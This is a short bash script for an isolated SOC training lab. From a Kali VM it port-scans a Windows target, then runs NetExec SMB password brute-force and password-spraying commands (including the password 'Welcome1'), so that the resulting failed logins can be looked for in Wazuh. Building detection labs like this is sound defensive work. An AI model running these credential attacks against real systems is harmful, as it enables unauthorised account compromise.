#!/usr/bin/env bash
# Skenario 01: Brute force SMB dari Kali ke Windows (lab terisolasi).
# Jalankan dari laptop:
#   vagrant ssh kali -c "bash /vagrant/scenarios/01-brute-force-smb/run.sh"
set -euo pipefail
TARGET="${WIN_IP:-192.168.56.20}"

echo "[*] Recon port di $TARGET..."
nmap -Pn -p 445,3389 "$TARGET"

echo "[*] Uji login berulang user labuser lewat SMB..."
nxc smb "$TARGET" -u labuser -p /opt/soclab/passwords.txt --continue-on-success || true

echo "[*] Uji satu password ke beberapa user..."
nxc smb "$TARGET" -u /opt/soclab/users.txt -p 'Welcome1' --continue-on-success || true

echo "[+] Selesai. Buka Wazuh > Threat Hunting, filter rule.groups:authentication_failed"
